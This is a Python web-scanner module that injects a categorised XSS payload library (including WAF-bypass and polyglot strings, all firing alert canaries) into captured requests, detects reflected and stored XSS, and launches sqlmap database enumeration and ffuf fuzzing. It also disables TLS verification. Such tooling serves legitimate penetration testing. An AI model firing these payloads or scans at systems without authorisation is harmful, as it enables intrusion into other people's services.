import json
import uuid
import requests
import warnings
from urllib3.exceptions import InsecureRequestWarning
from rich.table import Table
from rich import box
from rich.console import Console
from rich.prompt import Prompt
import subprocess
import os
from urllib.parse import urlparse

# Suppress InsecureRequestWarning
warnings.simplefilter('ignore', InsecureRequestWarning)

console = Console()

class ActiveScanner:
    CANARY_PREFIX = "mkz_t00l_"
    
    # Comprehensive XSS payload library
    XSS_PAYLOADS = {
        "basic": [
            "<script>alert('{canary}')</script>",
            "<img src=x onerror=alert('{canary}')>",
            "<svg onload=alert('{canary}')>",
        ],
        "attribute_escape": [
            "'><script>alert('{canary}')</script>",
            '"><script>alert(\'{canary}\')</script>',
            "' autofocus onfocus=alert('{canary}')",
            '" autofocus onfocus=alert(\'{canary}\')',
        ],
        "tag_specific": [
            "<body onload=alert('{canary}')>",
            "<input onfocus=alert('{canary}') autofocus>",
            "<select onfocus=alert('{canary}') autofocus>",
            "<textarea onfocus=alert('{canary}') autofocus>",
            "<keygen onfocus=alert('{canary}') autofocus>",
            "<marquee onstart=alert('{canary}')>",
            "<details open ontoggle=alert('{canary}')>",
        ],
        "advanced": [
            "<iframe src='javascript:alert(\"{canary}\")'></iframe>",
            "<object data='javascript:alert(\"{canary}\")'></object>",
            "<embed src='javascript:alert(\"{canary}\")'></embed>",
            "<img src=x:alert(alt) onerror=eval(src) alt='{canary}'>",
            "<svg><animate onbegin=alert('{canary}') attributeName=x dur=1s>",
        ],
        "obfuscation": [
            "<script>alert(String.fromCharCode(109,107,122))</script>",  # 'mkz' in charcode
            "<img src=x oneonerrorrror=alert('{canary}')>",
            "<svg/onload=alert('{canary}')>",
            "<img src=x onerror=\\u0061lert('{canary}')>",
        ],
        "protocol": [
            "javascript:alert('{canary}')",
            "data:text/html,<script>alert('{canary}')</script>",
            "vbscript:alert('{canary}')",
        ],
        "polyglot": [
            "'\"><img src=x onerror=alert('{canary}')>",
            "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert('{canary}')//'>",
        ],
        "waf_bypass": [
            "<img src='x' onerror='alert&#40;&#34;{canary}&#34;&#41;'>",
            "<svg onload=alert&lpar;'{canary}'&rpar;>",
            "<img src=x onerror=prompt`{canary}`>",
            "<iframe srcdoc='<script>alert&lpar;parent.{canary}&rpar;</script>'>",
        ],
        "canary_only": [
            "{canary}",  # Plain canary for basic reflection check
        ]
    }

    def __init__(self, timeout=15):
        self.session = requests.Session()
        self.session.verify = False  # Ignore SSL errors like Burp does
        self.timeout = timeout
        # Add retries
        from requests.adapters import HTTPAdapter
        from urllib3.util.retry import Retry
        retry_strategy = Retry(
            total=3,
            backoff_factor=1,
            status_forcelist=[429, 500, 502, 503, 504],
        )
        adapter = HTTPAdapter(max_retries=retry_strategy)
        self.session.mount("http://", adapter)
        self.session.mount("https://", adapter)

    def build_request_args(self, session_data, inject_param=None, inject_value=None):
        """Reconstructs the request, optionally injecting a payload into a specific parameter"""
        try:
            req_data = session_data.get('request', {})
            url = req_data.get('url')
            method = req_data.get('method', 'GET').upper()

            if not url:
                raise ValueError("Missing URL in session data")

            # Reconstruct headers (excluding Content-Length as requests calculates it)
            headers = {}
            for h in req_data.get('headers', []):
                if not h.startswith("Content-Length:") and ": " in h:
                    k, v = h.split(": ", 1)
                    headers[k] = v

            # Reconstruct parameters/body
            params = {}
            body_params = {}  # Collect body parameters
            data = req_data.get('body', '')  # Start with original body

            for p in req_data.get('parameters', []):
                p_name = p.get('name')
                p_value = p.get('value', '')
                p_type = p.get('type')

                # Inject our payload if this is the target parameter
                if inject_param and p_name == inject_param:
                    p_value = inject_value

                # Parameter types from Burp: 0=URL, 1=Body, 2=Cookie
                if p_type == 0 or p_type == 'URL':  # URL parameter
                    params[p_name] = p_value
                elif p_type == 1 or p_type == 'Body':  # Body parameter
                    body_params[p_name] = p_value
                elif p_type == 2:  # Cookie - add to headers
                    if 'Cookie' in headers:
                        # Update existing cookie
                        cookies = dict(c.split('=', 1) for c in headers['Cookie'].split('; '))
                        cookies[p_name] = p_value
                        headers['Cookie'] = '; '.join(f'{k}={v}' for k, v in cookies.items())
                    else:
                        headers['Cookie'] = f'{p_name}={p_value}'

            # Reconstruct body based on original content type
            if body_params:
                content_type = headers.get("Content-Type", "")
                
                if "application/json" in content_type:
                    # JSON body
                    data = json.dumps(body_params)
                    
                elif "multipart/form-data" in content_type:
                    # Multipart - let requests handle it and remove Content-Type so it can set boundary
                    data = None
                    files = {k: (None, v) for k, v in body_params.items()}
                    # Remove Content-Type so requests can set it with boundary
                    if "Content-Type" in headers:
                        del headers["Content-Type"]
                    return {
                        "method": method,
                        "url": url,
                        "headers": headers,
                        "params": params,
                        "files": files  # Use files parameter for multipart
                    }
                    
                elif "application/x-www-form-urlencoded" in content_type or not content_type:
                    # Form-urlencoded (default for POST)
                    from urllib.parse import urlencode
                    data = urlencode(body_params)
                    
                elif "text/xml" in content_type or "application/xml" in content_type:
                    # XML - preserve original body, do simple string replacement
                    for param_name, param_value in body_params.items():
                        # Try to find and replace the parameter value in XML
                        import re
                        # Match <paramName>value</paramName> or similar patterns
                        pattern = f'(<{param_name}[^>]*>)([^<]*)(</\s*{param_name}>)'
                        if re.search(pattern, data):
                            data = re.sub(pattern, f'\\g<1>{param_value}\\g<3>', data)
                    
                else:
                    # Unknown content type - try to preserve structure
                    # If original body exists, try simple string replacement
                    if data:
                        import re
                        from urllib.parse import parse_qs
                        # Try parsing as form data
                        try:
                            parsed = parse_qs(data)
                            if parsed:  # It's parseable as form data
                                from urllib.parse import urlencode
                                data = urlencode(body_params)
                            else:
                                # Try simple replacement in raw body
                                for param_name, param_value in body_params.items():
                                    # Replace param=oldvalue with param=newvalue
                                    data = re.sub(f'{param_name}=[^&]*', f'{param_name}={param_value}', data)
                        except:
                            # Fallback: default to form-urlencoded
                            from urllib.parse import urlencode
                            data = urlencode(body_params)
                    else:
                        # No original body, create form-urlencoded
                        from urllib.parse import urlencode
                        data = urlencode(body_params)

            return {
                "method": method,
                "url": url,
                "headers": headers,
                "params": params,
                "data": data
            }
        except Exception as e:
            console.print(f"[red]Error building request arguments: {e}[/red]")
            import traceback
            console.print(f"[red]{traceback.format_exc()}[/red]")
            return {}

    def run_xss_verification(self, session_data):
        """Production-Ready XSS Detection - Detects Reflected & Stored XSS"""
        req_data = session_data.get('request', {})
        parameters = req_data.get('parameters', [])
        method = req_data.get('method', 'GET').upper()
        url = req_data.get('url', '')

        if not parameters:
            console.print("[yellow]No parameters found in this request to test.[/yellow]")
            return

        console.print(f"\n[cyan]🎯 Active XSS Canary Verification[/cyan]")
        console.print(f"[dim]Method: {method} | URL: {url[:70]}...[/dim]")
        console.print(f"[dim]Parameters: {len(parameters)} | Timeout: {self.timeout}s[/dim]")
        
        # Parameter selection
        console.print(f"\n[bold cyan]Parameters available:[/bold cyan]")
        type_map = {0: 'URL', 1: 'Body', 2: 'Cookie'}
        for idx, p in enumerate(parameters):
            p_type = type_map.get(p.get('type'), 'Unknown')
            console.print(f"  {idx+1}. {p.get('name')} ({p_type})")
        
        from rich.prompt import Confirm
        test_all = Confirm.ask("\n[bold]Test all parameters?[/bold]", default=True)
        
        params_to_test = []
        if test_all:
            params_to_test = parameters
        else:
            param_input = Prompt.ask("[bold]Enter parameter numbers to test (comma-separated, e.g., 1,3)[/bold]")
            try:
                indices = [int(x.strip())-1 for x in param_input.split(',')]
                params_to_test = [parameters[i] for i in indices if 0 <= i < len(parameters)]
            except:
                console.print("[red]Invalid input, testing all parameters[/red]")
                params_to_test = parameters
        
        # Payload selection
        console.print(f"\n[bold cyan]Payload categories available:[/bold cyan]")
        payload_cats = list(self.XSS_PAYLOADS.keys())
        for idx, cat in enumerate(payload_cats):
            count = len(self.XSS_PAYLOADS[cat])
            console.print(f"  {idx+1}. {cat.replace('_', ' ').title()} ({count} payloads)")
        
        console.print(f"  [dim]a. All categories ({sum(len(v) for v in self.XSS_PAYLOADS.values())} total)[/dim]")
        console.print(f"  [dim]q. Quick test (basic + attribute_escape + canary_only)[/dim]")
        
        payload_input = Prompt.ask("\n[bold]Select categories (comma-separated numbers, 'a' for all, 'q' for quick)[/bold]", 
                                   default="q")
        
        selected_payloads = []
        if payload_input.lower() == 'a':
            # All payloads
            for cat_payloads in self.XSS_PAYLOADS.values():
                selected_payloads.extend(cat_payloads)
        elif payload_input.lower() == 'q':
            # Quick test - most common
            selected_payloads.extend(self.XSS_PAYLOADS['basic'])
            selected_payloads.extend(self.XSS_PAYLOADS['attribute_escape'])
            selected_payloads.extend(self.XSS_PAYLOADS['canary_only'])
        else:
            try:
                indices = [int(x.strip())-1 for x in payload_input.split(',')]
                for idx in indices:
                    if 0 <= idx < len(payload_cats):
                        selected_payloads.extend(self.XSS_PAYLOADS[payload_cats[idx]])
            except:
                console.print("[red]Invalid input, using quick test[/red]")
                selected_payloads.extend(self.XSS_PAYLOADS['basic'])
                selected_payloads.extend(self.XSS_PAYLOADS['canary_only'])
        
        console.print(f"\n[dim]Testing {len(params_to_test)} parameter(s) with {len(selected_payloads)} payload(s)[/dim]")
        
        # Debug mode
        debug_mode = Confirm.ask("[dim]Enable debug mode?[/dim]", default=False)
        
        # Stored XSS check URL
        from urllib.parse import urlparse
        parsed = urlparse(url)
        
        # Smart detection of where stored XSS might appear
        if '/comment' in url or '/post' in url:
            # For comment/post endpoints, check the post page
            import re
            post_id_match = re.search(r'postId=(\d+)', url)
            if post_id_match:
                check_url = f"{parsed.scheme}://{parsed.netloc}/post?postId={post_id_match.group(1)}"
            else:
                check_url = f"{parsed.scheme}://{parsed.netloc}/post"
        else:
            check_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        
        console.print(f"[yellow]💡 Tip:[/yellow] For stored XSS, checking: [dim]{check_url}[/dim]\n")
        
        results_table = Table(title="🛡️ XSS Verification Results", box=box.SIMPLE)
        results_table.add_column("Parameter", style="cyan", width=15)
        results_table.add_column("Reflected", style="bold", width=22)
        results_table.add_column("Stored", style="bold", width=22)
        results_table.add_column("Details", style="dim", width=35)

        vulnerabilities_found = []

        for p in params_to_test:
            p_name = p.get('name')
            p_type_int = p.get('type', 'unknown')
            p_type = type_map.get(p_type_int, str(p_type_int))

            # Generate unique canary for this parameter
            canary = f"mkz{uuid.uuid4().hex[:8]}"
            
            # Substitute canary into selected payloads
            test_payloads = [payload.format(canary=canary) for payload in selected_payloads]

            console.print(f"[bold cyan]Testing {p_name}[/bold cyan] ({p_type})...")

            best_reflected = {"status": "Safe", "payload": "", "location": ""}
            best_stored = {"status": "Not Stored", "payload": "", "location": ""}

            for payload_idx, payload in enumerate(test_payloads):
                try:
                    if debug_mode:
                        console.print(f"  [dim]→ Payload {payload_idx+1}/{len(test_payloads)}: {payload[:50]}...[/dim]")

                    # STEP 1: Submit the payload
                    req_args = self.build_request_args(session_data, inject_param=p_name, inject_value=payload)
                    if not req_args:
                        continue

                    if debug_mode:
                        console.print(f"  [dim]Request URL: {req_args.get('url')}[/dim]")
                        console.print(f"  [dim]Request params: {req_args.get('params')}[/dim]")
                        if req_args.get('data'):
                            console.print(f"  [dim]Request body: {str(req_args.get('data'))[:100]}...[/dim]")

                    console.print(f"  [dim]Submitting payload {payload_idx+1}/{len(test_payloads)}...[/dim]", end=" ")
                    response = self.session.request(**req_args, timeout=self.timeout)
                    resp_text = response.text
                    resp_headers = dict(response.headers)
                    
                    if debug_mode:
                        console.print(f"[dim]Response length: {len(resp_text)} chars[/dim]")
                        if p_name in resp_text or canary in resp_text or payload in resp_text:
                            console.print(f"[dim]Response contains parameter name or payload![/dim]")

                    # Check REFLECTED in immediate response
                    canary_found = canary in resp_text
                    payload_found = payload in resp_text
                    
                    if debug_mode:
                        console.print(f"[dim]Canary '{canary}' in response: {canary_found}[/dim]")
                        console.print(f"[dim]Payload in response: {payload_found}[/dim]")
                    
                    if payload_found:
                        idx = resp_text.find(payload)
                        context = resp_text[max(0, idx-40):min(len(resp_text), idx+len(payload)+40)]
                        
                        best_reflected = {
                            "status": "[red]VULNERABLE[/red]",
                            "payload": payload,
                            "location": f"Body: ...{context[:50]}..."
                        }
                        console.print("[bold red]✓ REFLECTED VULN![/bold red]")
                        vulnerabilities_found.append({
                            "type": "Reflected XSS",
                            "param": p_name,
                            "payload": payload,
                            "location": "Response body"
                        })
                        break  # Found vuln, no need to test more
                        
                    elif canary_found:
                        if best_reflected["status"] == "Safe":
                            best_reflected = {
                                "status": "[yellow]Reflected (filtered)[/yellow]",
                                "payload": payload,
                                "location": "Canary found, tags removed"
                            }
                            console.print("[yellow]○ Filtered[/yellow]")
                    
                    # Check headers
                    for header_name, header_value in resp_headers.items():
                        if payload in str(header_value):
                            best_reflected = {
                                "status": "[red]VULNERABLE[/red]",
                                "payload": payload,
                                "location": f"Header: {header_name}"
                            }
                            vulnerabilities_found.append({
                                "type": "Reflected XSS",
                                "param": p_name,
                                "payload": payload,
                                "location": f"Response header: {header_name}"
                            })
                            console.print("[bold red]✓ REFLECTED (Header)![/bold red]")
                            break

                    if best_reflected["status"] == "[red]VULNERABLE[/red]":
                        break  # Found reflected vuln

                    # STEP 2: Check for STORED XSS (only on first payload to save time)
                    if payload_idx == 0:
                        console.print("[dim]Checking if stored...[/dim]", end=" ")
                        import time
                        time.sleep(1)  # Give backend time to process
                        
                        try:
                            stored_req_args = {
                                "method": "GET",
                                "url": check_url,
                                "headers": req_args.get("headers", {}),
                                "params": {},
                                "data": ""
                            }
                            
                            stored_response = self.session.request(**stored_req_args, timeout=self.timeout)
                            stored_text = stored_response.text
                            
                            if payload in stored_text:
                                idx = stored_text.find(payload)
                                context = stored_text[max(0, idx-40):min(len(stored_text), idx+len(payload)+40)]
                                
                                best_stored = {
                                    "status": "[red]STORED VULN![/red]",
                                    "payload": payload,
                                    "location": f"Persistent at {check_url[:40]}..."
                                }
                                console.print("[bold red]💥 STORED XSS![/bold red]")
                                vulnerabilities_found.append({
                                    "type": "Stored XSS",
                                    "param": p_name,
                                    "payload": payload,
                                    "location": f"Appears on {check_url}"
                                })
                                break
                                
                            elif canary in stored_text:
                                if best_stored["status"] == "Not Stored":
                                    best_stored = {
                                        "status": "[yellow]Stored (filtered)[/yellow]",
                                        "payload": payload,
                                        "location": "Canary persists, tags removed"
                                    }
                                    console.print("[yellow]⚠ Stored but filtered[/yellow]")
                            else:
                                console.print("[green]Not stored[/green]")
                        except Exception as e:
                            if debug_mode:
                                console.print(f"[dim]Error checking stored: {e}[/dim]")
                            console.print("[yellow]Check failed[/yellow]")

                except requests.exceptions.Timeout:
                    console.print("[red]Timeout[/red]")
                    continue
                except Exception as e:
                    if debug_mode:
                        console.print(f"[red]Error: {e}[/red]")
                        import traceback
                        console.print(f"[red]{traceback.format_exc()}[/red]")
                    continue

            # No reflected vuln found in any payload
            if best_reflected["status"] == "Safe":
                console.print(f"  [green]✓ No reflected XSS in {p_name}[/green]")

            # Add results row
            details = best_reflected.get("location") or best_stored.get("location") or "No XSS detected"
            results_table.add_row(
                f"{p_name}",
                best_reflected["status"],
                best_stored["status"],
                details[:35]
            )
            console.print()

        console.print(results_table)
        
        # Final summary
        console.print()
        if vulnerabilities_found:
            console.print(f"[bold red]🚨 {len(vulnerabilities_found)} VULNERABILITY(IES) FOUND![/bold red]\n")
            for i, vuln in enumerate(vulnerabilities_found, 1):
                console.print(f"  {i}. [red]{vuln['type']}[/red] in parameter '[cyan]{vuln['param']}[/cyan]'")
                console.print(f"     Payload: [yellow]{vuln['payload'][:60]}...[/yellow]")
                console.print(f"     Location: [dim]{vuln['location']}[/dim]\n")
        else:
            console.print("[bold green]✓ No XSS vulnerabilities detected[/bold green]")
            console.print("[dim]Note: Stored XSS detection is limited. Manual verification recommended.[/dim]")
        
        console.print("\n[dim]Press Enter to return to menu...[/dim]")
        input()

    def _build_raw_request_file(self, session_data, filename="temp_req.txt", inject_fuzz=False):
        """Converts Burp JSON data back into a raw HTTP request file."""
        req = session_data.get('request', {})
        method = req.get('method', 'GET')
        url = req.get('url', '')

        parsed_url = urlparse(url)
        path = parsed_url.path
        if parsed_url.query:
            path += f"?{parsed_url.query}"
        if not path:
            path = "/"

        raw = f"{method} {path} HTTP/1.1\n"

        # Headers
        for header in req.get('headers', []):
            raw += f"{header}\n"

        raw += "\n"  # Blank line separating headers from body

        # Body
        body = req.get('body', '')
        if body:
            raw += f"{body}\n"

        with open(filename, "w", encoding="utf-8") as f:
            f.write(raw)

        return filename

    def launch_sqlmap(self, session_data):
        """Wraps SQLMap via subprocess"""
        console.print("\n[cyan]Generating raw request for SQLMap...[/cyan]")
        req_file = self._build_raw_request_file(session_data, "temp_sqlmap.txt")

        console.print("[yellow]Executing: sqlmap -r temp_sqlmap.txt --batch --dbs[/yellow]\n")
        try:
            # --batch skips user input (uses default behavior)
            # --dbs enumerates databases
            subprocess.run(["sqlmap", "-r", req_file, "--batch", "--dbs"])
        except FileNotFoundError:
            console.print("[red]Error: SQLMap is not installed or not in your system PATH.[/red]")
        finally:
            if os.path.exists(req_file):
                os.remove(req_file)

        console.print("\n[dim]Press Enter to return to menu...[/dim]")
        input()

    def launch_ffuf(self, session_data):
        """Wraps ffuf via subprocess"""
        console.print("\n[cyan]Generating raw request for ffuf...[/cyan]")

        # In a real workflow, you'd want to ask the user where to place the 'FUZZ' keyword.
        # For this tool, we just dump the raw file and let the user know they need to edit it,
        # OR we can prompt them for a wordlist right here.
        req_file = self._build_raw_request_file(session_data, "temp_ffuf.txt")

        console.print(
            "[bold red]Note:[/bold red] You must manually add the 'FUZZ' keyword to the target parameter in 'temp_ffuf.txt'.")

        wordlist = Prompt.ask("[bold yellow]Enter path to wordlist[/bold yellow]",
                              default="/usr/share/wordlists/dirb/common.txt")

        # Pause to let the user edit the file if they want
        Prompt.ask(
            f"[dim]Add 'FUZZ' to {req_file} in another terminal, then press Enter to run...[/dim]")

        console.print(f"\n[yellow]Executing: ffuf -request {req_file} -w {wordlist}[/yellow]\n")
        try:
            subprocess.run(["ffuf", "-request", req_file, "-w", wordlist])
        except FileNotFoundError:
            console.print("[red]Error: ffuf is not installed or not in your system PATH.[/red]")
        finally:
            if os.path.exists(req_file):
                os.remove(req_file)

        console.print("\n[dim]Press Enter to return to menu...[/dim]")
        input()